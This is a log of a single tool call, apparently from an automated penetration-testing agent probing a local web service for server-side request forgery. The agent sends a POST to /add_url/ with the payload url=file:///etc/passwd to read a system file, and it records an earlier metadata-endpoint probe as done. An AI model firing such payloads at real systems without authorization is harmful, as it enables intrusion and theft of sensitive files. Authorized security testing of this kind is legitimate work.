# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试/add_url/ POST file协议载荷完成剩余验证

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, timeout 10s","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"method\": \"POST\", \"url\": \"http://127.0.0.1:5003/add_url/\", \"post-params\": \"url=file:///etc/passwd\", \"timeout\": 10, \"show-request\": \"yes\", \"redirect-times\": 3, \"https\": \"auto\"}","human_readable_thought":"测试/add_url/ POST file协议载荷完成剩余验证","identifier":"ssrf_slash_file_test","next_movements":[{"id":"ssrf_slash_meta","op":"done"},{"id":"ssrf_slash_file","op":"doing"}]}
```

